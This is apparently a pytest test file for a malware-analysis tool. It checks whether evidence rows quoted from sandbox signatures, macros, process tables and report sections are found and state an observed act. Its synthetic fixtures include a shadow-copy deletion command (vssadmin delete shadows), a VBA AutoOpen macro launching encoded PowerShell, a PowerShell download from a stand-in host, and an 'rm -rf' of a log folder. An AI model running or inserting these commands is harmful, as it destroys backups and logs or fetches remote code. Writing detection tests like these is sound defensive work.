"""The row check refuses only what it sees to show no act.

A macro, a script and a link that runs a command are code; what a sandbox's
signature was seen on is an event in any sandbox's form; a row is searched in
all the judge was shown of its entry. Where a row's kind or its place cannot be
settled, the row stands and a note says so; a label, an import, a bare
signature and a listed string do not stand.

Every value is synthetic.
"""

from __future__ import annotations

import json
from typing import Any

import pytest

from malspark.extractors.act_rows import ActRows, RowCheck, folded, row_stands
from malspark.schemas.evidence import LedgerEntry
from malspark.schemas.isr_models import (
    ROW_KIND_UNREAD,
    ROW_NOT_FOUND,
    ROW_OF_THE_FILE,
    ROW_SHORTENED,
    judge_row_note,
)
from tests.linear_cost import assert_scales_grown

STANDS = RowCheck()
WITH_A_NOTE = RowCheck(note=ROW_KIND_UNREAD)
COMMAND = "cmd.exe /c vssadmin delete shadows /all"
NO_EVENT = "the row it quoted of ev_0001 states no event of the run"


def _entry(held: Any, kind: str = "", tool: str = "any_tool", **more: Any) -> LedgerEntry:
    text = held if isinstance(held, str) else json.dumps(held)
    return LedgerEntry(
        id="ev_0001",
        agent="a",
        tool=tool,
        output=text,
        structured=None if isinstance(held, str) else held,
        **({"facts": {"v": 1, "kind": kind}} if kind else {}),
        **more,
    )


def _check(entry: LedgerEntry, row: Any, texts: dict[str, str] | None = None) -> RowCheck:
    said = row if isinstance(row, str) else json.dumps(row)
    return ActRows([entry], texts).check("ev_0001", said)


VBA = (
    "Sub AutoOpen()\n  Dim o As Object\n"
    '  Set o = CreateObject("WScript.Shell")\n  o.Run "powershell -enc QQBB", 0\nEnd Sub\n'
)
POWERSHELL = "$u = 'http://a.example/x'\nInvoke-WebRequest -Uri $u -OutFile $env:TEMP\\x\n"
SHELL = "#!/bin/sh\nif [ -f /tmp/x ]; then\n  rm -rf /var/log/app\nfi\n"
PYTHON = "import socket\ndef go(host):\n    s = socket.create_connection((host, 443))\n"
SMALI = (
    '.method public onReceive()V\n    const-string v0, "pm list"\n'
    "    invoke-virtual {v1, v0}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)V\n.end method\n"
)


class TestSourceTextIsCode:
    @pytest.mark.parametrize(
        ("kind", "held", "row"),
        [
            ("vba_macros", {"macros": [{"stream": "M", "code": VBA}]}, 'o.Run "powershell -enc'),
            ("deobfuscated_script", {"text": 's.Run("cmd /c x.bat");'}, 's.Run("cmd /c x.bat")'),
            ("dde_links", {"links": [f"DDEAUTO {COMMAND}"]}, f"DDEAUTO {COMMAND}"),
        ],
        ids=["macro", "script", "link"],
    )
    def test_by_its_declared_kind(self, kind: str, held: Any, row: str) -> None:
        entry = _entry(held, kind)

        assert _check(entry, row) == STANDS
        # A miscopied line is no reason to lose the technique, as in any code.
        assert _check(entry, "o.Other(everything)") == RowCheck("", False, ROW_NOT_FOUND)

    @pytest.mark.parametrize("held", [VBA, POWERSHELL, SHELL, PYTHON, SMALI])
    def test_by_its_shape_where_nobody_declared_it(self, held: str) -> None:
        line = held.splitlines()[1].strip()

        assert _check(_entry(held), line) == STANDS
        assert _check(_entry({"result": held}), line) == STANDS

    def test_the_source_kinds_the_servers_are_asked_for_are_among_them(self) -> None:
        from malspark.core.pack_steps import SERVER_STEP_KINDS
        from malspark.core.undeclared_tools import SOURCE_TEXT_KINDS

        assert {"vba_macros", "dde_links", "deobfuscated_script"} == SOURCE_TEXT_KINDS & set(
            SERVER_STEP_KINDS
        )


class TestAnUnknownKind:
    @pytest.mark.parametrize(
        ("held", "row"),
        [
            ('openat(AT_FDCWD, "/etc/passwd", O_RDONLY) = 3\nread(3, "root", 4) = 4', "openat(AT"),
            ("PID TTY TIME CMD\n 812 ? 00:00:01 /usr/bin/x --hide", "/usr/bin/x --hide"),
            ("time,process,event\n1,a.exe,deleted C:\\x.txt", "a.exe,deleted C:\\x.txt"),
            ({"written": ["C:\\Users\\a\\x.lnk"]}, "C:\\Users\\a\\x.lnk"),
            ("[2001:db8::1]:49200 -> [2001:db8::2]:443", "[2001:db8::2]:443"),
            ({"processes": [{"pid": 7, "name": "updater.exe"}]}, '"name": "updater.exe"'),
        ],
        ids=["calls", "process table", "rows of commas", "files", "flow", "a bare process"],
    )
    def test_a_row_found_stands(self, held: Any, row: str) -> None:
        checked = _check(_entry(held), row)

        assert (checked.refused, checked.found) == ("", True)

    def test_and_says_that_its_kind_was_not_settled(self) -> None:
        entry = _entry({"written": ["C:\\Users\\a\\x.lnk"]})

        assert _check(entry, "C:\\Users\\a\\x.lnk") == WITH_A_NOTE
        assert _check(_entry({"found": ["thing one"]}, "call_chains"), "thing one") == WITH_A_NOTE
        assert ActRows([entry]).can_show("ev_0001")

    @pytest.mark.parametrize(
        ("held", "row"),
        [
            ({"signatures": [{"name": "Deletes copies", "severity": 3}]}, "Deletes copies"),
            ({"matches": [{"rule": "encrypts data", "tags": ["x"]}]}, '"rule": "encrypts data"'),
            ({"imports": [{"library": "a.dll", "name": "CreateFileW"}]}, "CreateFileW"),
            ({"strings": ["vssadmin delete shadows"]}, "vssadmin delete shadows"),
            ({"address": "00401000", "hex": "63 6d 64", "data": [99, 109, 100]}, "63 6d 64"),
        ],
        ids=["signature", "rule", "import", "string", "bytes"],
    )
    def test_a_name_a_label_and_bytes_do_not(self, held: Any, row: str) -> None:
        assert row_stands(_entry(held), row)

    @pytest.mark.parametrize(
        ("under", "row"),
        [
            ("imports", {"library": "a.dll", "name": "CreateFileW"}),
            ("exports", {"name": "DllRegisterServer", "ordinal": 1, "address": "0x1000"}),
            ("sections", {"name": ".text", "entropy": 7.9, "flags": "CODE|READ"}),
            ("resources", {"name": "RT_RCDATA/101", "language": "en-US", "size": 4096}),
            ("matches", {"rule": "Encrypts", "meta": {"author": "x"}, "strings": ["$a"]}),
            ("rules", {"name": "encrypt data", "namespace": "data/encrypt", "scope": "function"}),
            ("engines", {"name": "EngineA", "result": "Trojan.Gen"}),
            ("strings", {"name": "s_1", "value": "vssadmin delete shadows"}),
            ("found", {"name": "s_1", "value": "vssadmin delete shadows"}),
            ("functions", {"name": "FUN_00401000", "size": "120"}),
            ("found", {"at": "0x401000", "target": "0x402000", "sort": "jump"}),
        ],
        ids=lambda value: value if isinstance(value, str) else "",
    )
    def test_a_whole_row_of_the_file_never_stands_as_settled(
        self, under: str, row: dict[str, Any]
    ) -> None:
        checked = _check(_entry({under: [row]}), row)

        assert checked.refused or checked == WITH_A_NOTE

    @pytest.mark.parametrize(
        ("kind", "held", "row"),
        [
            ("format_info", {"sections": [{"name": ".text", "entropy": "7.9 high"}]}, "7.9 high"),
            ("program_info", {"program": {"name": "a", "language": "x86:LE:64"}}, "x86:LE:64"),
            (
                "listing",
                {"functions": [{"name": "FUN_00401000", "note": "a stub of one"}]},
                "a stub of one",
            ),
            ("crypto_constants", {"found": [{"name": "AES", "where": "table one"}]}, "table one"),
        ],
    )
    def test_a_kind_that_tells_of_the_file_says_so(self, kind: str, held: Any, row: str) -> None:
        assert _check(_entry(held, kind), row) == RowCheck(note=ROW_OF_THE_FILE)

    def test_an_instruction_a_scan_found_is_not_told_as_a_row_of_the_file(self) -> None:
        found = {"address": "0x140012340", "instruction": "RDTSC", "function": "FUN_140012300"}

        checked = _check(_entry({"findings": [found]}, "anti_analysis_scan"), found)

        assert checked == WITH_A_NOTE

    @pytest.mark.parametrize(
        "held",
        [
            "Two steps.\nStart-menu entries point to it.\nCopy-paste of text is blocked.",
            "reading imports\ndone\nreading strings\ndone\nread all of it",
            "[main]\nset mode = fast\nset limit = 10",
            "import kernel32\nimport user32",
            "GetProcAddress\n#!/bin/sh\nif [ -f /x ]; then\nLoadLibraryA",
            "function main() found at one place",
        ],
        ids=["prose", "log", "settings", "imports", "strings", "a line on a routine"],
    )
    def test_a_text_that_only_looks_like_a_script_in_places_is_no_code(self, held: str) -> None:
        line = held.splitlines()[-1]

        assert _check(_entry(held), line) == WITH_A_NOTE
        assert _check(_entry({"log": held, "found": ["thing one"]}), "thing one") == WITH_A_NOTE

    def test_a_label_beside_a_record_does_not_and_the_record_does(self) -> None:
        held = {
            "rules": [{"rule": "encrypts data"}],
            "files": [{"path": "C:\\Users\\a\\x.lnk", "written": True}],
        }

        assert _check(_entry(held), "encrypts data") == RowCheck(NO_EVENT)
        assert _check(_entry(held), "C:\\Users\\a\\x.lnk").refused == ""


MARKS = [
    {"ioc": "HKCU\\Software\\Run\\upd"},
    {"command": COMMAND},
    {"service": "updsvc"},
    {"signature": "Deletes copies", "event": "shadow copies removed"},
    {"signature": "Deletes copies", "values": {"port": 4444}},
]


class TestASignature:
    @pytest.mark.parametrize("mark", MARKS, ids=["indicator", "command", "service", "event", "n"])
    def test_what_it_was_seen_on_is_an_event_without_a_process(self, mark: dict[str, Any]) -> None:
        entry = _entry(
            {"signatures": [{"name": "Deletes copies", "severity": 3, "marks": [mark]}]},
            "sandbox_signatures",
        )

        assert _check(entry, mark) == STANDS
        assert _check(entry, {"name": "Deletes copies", "severity": 3}) == RowCheck(NO_EVENT)
        assert _check(entry, "Deletes copies").refused

    def test_a_command_beside_its_name_is_one_and_its_rule_s_words_are_not(self) -> None:
        head = {"name": "Deletes copies", "description": "removes copies", "command": COMMAND}
        entry = _entry({"signatures": [head]}, "sandbox_signatures")

        assert _check(entry, head) == STANDS
        assert _check(entry, "removes copies") == RowCheck(NO_EVENT)

    @pytest.mark.parametrize(
        "words", ["Views/modifies the settings", "Stops the service(s) of a product"]
    )
    def test_a_slash_or_a_plural_in_a_rule_s_words_is_none(self, words: str) -> None:
        head = {"name": "Deletes copies", "description": words}

        assert _check(_entry({"signatures": [head]}, "sandbox_signatures"), head).refused

    def test_a_description_that_names_what_it_saw_is_an_event(self) -> None:
        head = {"name": "Deletes copies", "description": f"a.exe started {COMMAND}"}

        assert _check(_entry({"signatures": [head]}, "sandbox_signatures"), head) == STANDS


SHELL_IMAGE = "C:\\Windows\\System32\\powershell.exe"
MATCH = {
    "title": "Shell started without a console",
    "level": "medium",
    "tags": ["attack.execution"],
    "matched_fields": {"Image": SHELL_IMAGE},
}


class TestARuleMatchOnAnEvent:
    @pytest.mark.parametrize(
        "row",
        [
            MATCH["matched_fields"],
            f'"matched_fields": {json.dumps(MATCH["matched_fields"])}',
            f"Image: {SHELL_IMAGE}",
            MATCH,
        ],
        ids=["the fields", "under their key", "as text", "the whole match"],
    )
    def test_on_a_process_image_alone_states_that_event(self, row: Any) -> None:
        assert _check(_entry({"matches": [MATCH]}, "event_rules"), row) == STANDS

    @pytest.mark.parametrize("name", ["title", "level", "tags"])
    def test_its_own_words_alone_state_none(self, name: str) -> None:
        entry = _entry({"matches": [MATCH]}, "event_rules")

        assert _check(entry, {name: MATCH[name]}) == RowCheck(NO_EVENT)

    def test_a_signature_s_process_alone_is_still_no_event(self) -> None:
        mark = {"process_name": SHELL_IMAGE, "event": "started"}
        entry = _entry({"signatures": [{"name": "x y z", "marks": [mark]}]}, "sandbox_signatures")

        assert _check(entry, {"process_name": SHELL_IMAGE}) == RowCheck(NO_EVENT)


ACTOR = {"id": "p3", "image": "C:\\Temp\\a.exe", "platform_lineage": "sample"}
QUIET = {"process": {**ACTOR, "guest_pid": "4012"}, "task": "one", "times": 2}
ACTED = {
    "process": {**ACTOR, "guest_pid": "4012"},
    "task": "one",
    "target": {**ACTOR, "guest_pid": "812", "image": "C:\\Windows\\explorer.exe"},
}


def _signature_item(n: int, name: str, *rows: dict[str, Any]) -> dict[str, Any]:
    return {
        "id": f"d1/sig:{n}",
        "kind": "signatures",
        "fields": {"name": name, "description": "Lists running processes"},
        "indicators": list(rows),
        "indicators_read": "all that were stated",
        "indicators_stated": 412,
        "indicators_left_out": {"not_listed": 370},
    }


class TestARowBesideAnothersEvent:
    NAMED = _signature_item(1, "Lists processes", *[QUIET] * 3)
    ENTRY = _entry(
        {"items": [NAMED, _signature_item(2, "Writes to another", ACTED)]}, "sandbox_items"
    )

    @pytest.mark.parametrize("row", [QUIET, NAMED], ids=["indicator", "item"])
    def test_has_none_of_its_own(self, row: dict[str, Any]) -> None:
        assert _check(self.ENTRY, row) == RowCheck(NO_EVENT)
        listed = _entry({"indicators": [QUIET, ACTED]}, "sandbox_signatures")
        assert _check(listed, QUIET) == RowCheck(NO_EVENT)
        # The process an act was done to is that act's.
        assert _check(self.ENTRY, ACTED) == _check(listed, ACTED) == STANDS

    def test_nor_where_it_is_copied_in_part(self) -> None:
        copied = json.dumps(self.NAMED)

        for end in (len(copied) // 2, len(copied) - 4):
            assert _check(self.ENTRY, copied[:end]) == RowCheck(NO_EVENT)
        copied = json.dumps(ACTED)
        assert _check(self.ENTRY, copied[: copied.rindex("explorer") + 12]) == STANDS

    def test_nor_in_an_entry_stored_shortened(self) -> None:
        held = {"items": [self.NAMED]}
        entry = _entry(held, "sandbox_items", truncated=True, chars_dropped=900)

        assert _check(entry, QUIET) == RowCheck(NO_EVENT)
        assert _check(entry, json.dumps(self.NAMED)[:-4]) == WITH_A_NOTE

    def test_a_copy_that_no_longer_says_whose_a_field_is_stands_with_a_note(self) -> None:
        copied = '"id": "p3", [...] "image": "C:\\\\Windows\\\\explorer.exe"'

        assert _check(self.ENTRY, copied) == WITH_A_NOTE


class TestWhatTheJudgeWasShown:
    MARK = {"signature": "Deletes copies", "description": f"command {COMMAND}"}

    def test_a_row_of_a_later_page_is_found(self) -> None:
        first = {"indicators": [{"signature": "Lists files", "description": "command dir /s"}]}
        entry = _entry(first, "sandbox_signatures", truncated=True, chars_dropped=900)
        shown = f"{entry.output.lower()}\n{json.dumps(self.MARK).lower()}"

        assert _check(entry, self.MARK, {"ev_0001": shown}) == STANDS
        named = {"signature": "Lists processes", "severity": 2}
        assert _check(entry, named, {"ev_0001": shown + json.dumps(named)}) == RowCheck(NO_EVENT)

    def test_a_row_of_an_answer_stored_cut_is_found(self) -> None:
        whole = json.dumps({"indicators": [self.MARK, {"signature": "Lists files"}]})
        entry = _entry(whole[:-20], "sandbox_signatures", truncated=True)

        assert _check(entry, self.MARK) == STANDS
        assert _check(entry, COMMAND) == WITH_A_NOTE
        assert _check(entry, "Deletes copies") == RowCheck(NO_EVENT)

    @pytest.mark.parametrize("kind", ["sandbox_signatures", "sandbox_network", "any_kind"])
    def test_a_row_not_in_what_is_left_of_it_stands_and_says_so(self, kind: str) -> None:
        held = {"indicators": [{"signature": "Lists files", "description": "command dir /s"}]}
        entry = _entry(held, kind, truncated=True, chars_dropped=900)

        assert _check(entry, self.MARK) == RowCheck("", False, ROW_SHORTENED)
        assert "the entry is stored shortened" in judge_row_note("ev_0001", ROW_SHORTENED)

    def test_a_row_in_no_part_of_a_whole_signature_answer_does_not(self) -> None:
        entry = _entry(
            {"indicators": [{**self.MARK, "description": "x y z"}]}, "sandbox_signatures"
        )

        assert _check(entry, self.MARK).refused == "the row it copied was not found in ev_0001"


def _item(kind: str, **fields: Any) -> dict[str, Any]:
    return {"id": f"d1/{kind}:1", "kind": kind, "fields": fields, "source": "sandbox"}


class TestAnItemIsReadByItself:
    FLOW = _item("network", dst="192.0.2.7", dport=443)
    FILE = _item("dropped", path="C:\\Users\\a\\x.lnk")
    KEY = _item("registry", key="HKCU\\Software\\Run\\upd")
    NAMED = _item("task.signatures", name="Lists processes", severity=2)

    @pytest.mark.parametrize("item", [FLOW, FILE, KEY], ids=["flow", "file", "key"])
    def test_a_record_stands_whatever_stands_beside_it(self, item: dict[str, Any]) -> None:
        process = _item("processes", pid=7, command_line=COMMAND)
        for beside in (process, self.NAMED):
            entry = _entry({"items": [beside, item]}, "sandbox_items")

            assert _check(entry, item) == STANDS
            assert _check(entry, item["fields"]) == STANDS

    @pytest.mark.parametrize("kind", ["signatures", "task.signatures", "launcher.signatures"])
    def test_a_signature_s_name_alone_does_not(self, kind: str) -> None:
        named = _item(kind, name="Lists processes", severity=2)

        assert _check(_entry({"items": [named]}, "sandbox_items"), "Lists processes").refused
        beside = _entry({"items": [named, self.FLOW]}, "sandbox_items")
        assert _check(beside, "Lists processes") == RowCheck(NO_EVENT)

    def test_a_process_with_a_name_and_no_command_line_is_a_record(self) -> None:
        row = {"pid": 7, "ppid": 4, "name": "updater.exe"}

        assert _check(_entry({"processes": [row]}, "sandbox_processes"), row) == STANDS
        items = {"items": [_item("processes", **row)]}
        assert _check(_entry(items, "sandbox_items"), "updater.exe") == STANDS

    def test_a_section_of_the_report_that_lists_texts_is_a_record(self) -> None:
        held = {"section": "summary", "value": {"executed_commands": [COMMAND], "write_keys": []}}

        assert _check(_entry(held, "sandbox_report_section"), COMMAND) == WITH_A_NOTE
        flow = {"src": "10.0.0.5", "dst": "192.0.2.7", "dport": 443}
        flows = {"section": "network", "rows": [flow]}
        assert _check(_entry(flows, "sandbox_report_section"), flow) == STANDS
        named = {"section": "signatures", "rows": [{"name": "Lists processes", "severity": 2}]}
        assert row_stands(_entry(named, "sandbox_report_section"), "Lists processes")

    @pytest.mark.parametrize(
        ("held", "row"),
        [
            ({"section": "target", "value": {"sha256": "ab" * 32, "type": "a file"}}, "ab" * 32),
            ({"section": "strings", "rows": [COMMAND]}, COMMAND),
            ({"section": "static", "value": {"imports": [{"name": "WriteFile"}]}}, "WriteFile"),
        ],
        ids=["hash", "string", "import"],
    )
    def test_a_section_that_tells_of_the_file_is_not_taken_for_one(
        self, held: dict[str, Any], row: str
    ) -> None:
        checked = _check(_entry(held, "sandbox_report_section"), row)

        assert checked.refused or checked == WITH_A_NOTE


class TestASmallChangeInTheCopy:
    HELD = {
        "indicators": [
            {
                "signature": "Writes a note",
                "description": "a.exe wrote C:\\caf\u00e9\\\U0001f600 note.txt and then closed it",
                "process": {"id": "12", "name": "a.exe"},
            },
            {
                "signature": "Other",
                "description": "b.exe wrote C:\\other.txt",
                "process": {"id": "13"},
            },
        ]
    }

    @pytest.mark.parametrize(
        "row",
        [
            '"description": "a.exe wrote C:\\\\caf\u00e9\\\\\U0001f600 note.txt and '
            'then closed it", "signature": "Writes a note"',
            '"signature": "Writes a note", [...] "name": "a.exe"}, '
            '"description": "a.exe wrote C:\\\\caf\u00e9"',
            '{"signature": "Writes a note", "description": "a.exe wrote [...] then closed it"}',
            '{"signature": "Writes a note", "description": "a.exe wrote C:\\\\caf\u00e9"}',
            "a.exe wrote C:\\cafe\u0301\\\U0001f600 note.txt",
            "a.exe wrote C:\\caf\u00e9\\\\ud83d\\ude00 note.txt",
            "a.exe wrote C:\\caf\u00e9 [\u2026] and then closed it",
        ],
        ids=[
            "fields in another order",
            "fields left out",
            "a cut in a field",
            "a field that ends early",
            "an accent of two characters",
            "an escaped character of two halves",
            "a cut in a text",
        ],
    )
    def test_costs_no_technique(self, row: str) -> None:
        assert _check(_entry(self.HELD, "sandbox_signatures"), row) == STANDS

    @pytest.mark.parametrize(
        "row",
        [
            '{"signature": "Writes a note", "description": "b.exe wrote [...] other.txt"}',
            "a.exe wrote [...] other.txt",
        ],
        ids=["fields", "text"],
    )
    def test_the_pieces_of_a_cut_row_stand_in_one_row(self, row: str) -> None:
        entry = _entry(self.HELD, "sandbox_signatures")

        assert _check(entry, row).refused == "the row it copied was not found in ev_0001"

    @pytest.mark.parametrize("flag", ['"started": true', '"exit_code": 0', '"marked": false'])
    def test_a_copy_with_a_lost_escape_and_a_flag_is_found(self, flag: str) -> None:
        # The path's backslash written once is no JSON, so the fields are read one by one.
        first, _, last = flag.partition(": ")
        row = {"pid": 7, "name": "C:\\Windows\\a.exe", first.strip('"'): json.loads(last)}
        entry = _entry({"processes": [row, {"pid": 8, "name": "b.exe"}]}, "sandbox_processes")

        assert _check(entry, f'{{{flag}, "name": "C:\\Windows\\a.exe"}}') == STANDS
        other = _check(entry, f'{{{flag}, "name": "C:\\Windows\\c.exe"}}')
        assert other == RowCheck("", False, ROW_NOT_FOUND)

    @pytest.mark.parametrize("path", ["C:\\\\Windows\\\\a.exe", "C:\\Windows\\a.exe"])
    @pytest.mark.parametrize(
        ("copied", "found"),
        [
            ('"success": false, "exit_code": 1', True),
            ('"success": FALSE', True),
            ('"exit_code": 1.0', True),
            ('"unknown": true', True),
            ('"success": true', False),
            ('"exit_code": 0', False),
        ],
    )
    def test_a_flag_the_record_states_otherwise_is_no_copy_of_it(
        self, path: str, copied: str, found: bool
    ) -> None:
        row = {"name": "C:\\Windows\\a.exe", "success": False, "exit_code": 1, "pid": 1204}
        entry = _entry(
            {"processes": [row, {"name": "b.exe", "success": True}]}, "sandbox_processes"
        )

        checked = _check(entry, f'{{{copied}, "name": "{path}"}}')

        assert checked == (STANDS if found else RowCheck("", False, ROW_NOT_FOUND))

    def test_a_copy_cut_in_a_number_is_found(self) -> None:
        entry = _entry({"processes": [{"name": "C:\\a.exe", "pid": 1204}]}, "sandbox_processes")

        assert _check(entry, '{"name": "C:\\a.exe", "pid": 1') == STANDS

    def test_two_copies_of_one_text_fold_alike(self) -> None:
        assert folded("caf\u00e9 \U0001f600") == folded("cafe\u0301 \\ud83d\\ude00")
        assert folded("a [...] b") == folded("a ... b") == folded("ab")


class TestTheCost:
    @pytest.mark.parametrize("kind", ["sandbox_signatures", "sandbox_items", ""])
    def test_is_linear_in_the_rows(self, kind: str) -> None:
        def build(size: int) -> LedgerEntry:
            rows = [
                {"kind": "signatures", "signature": "S", "description": f"writes C:\\{n}.txt"}
                for n in range(size * 10)
            ]
            rows.append({"kind": "network", "signature": "", "description": "x"})
            return _entry({"items": rows}, kind)

        absent = {"signature": "S", "description": "writes [...] nothing at all"}
        assert_scales_grown(build, 20, lambda entry: _check(entry, absent))
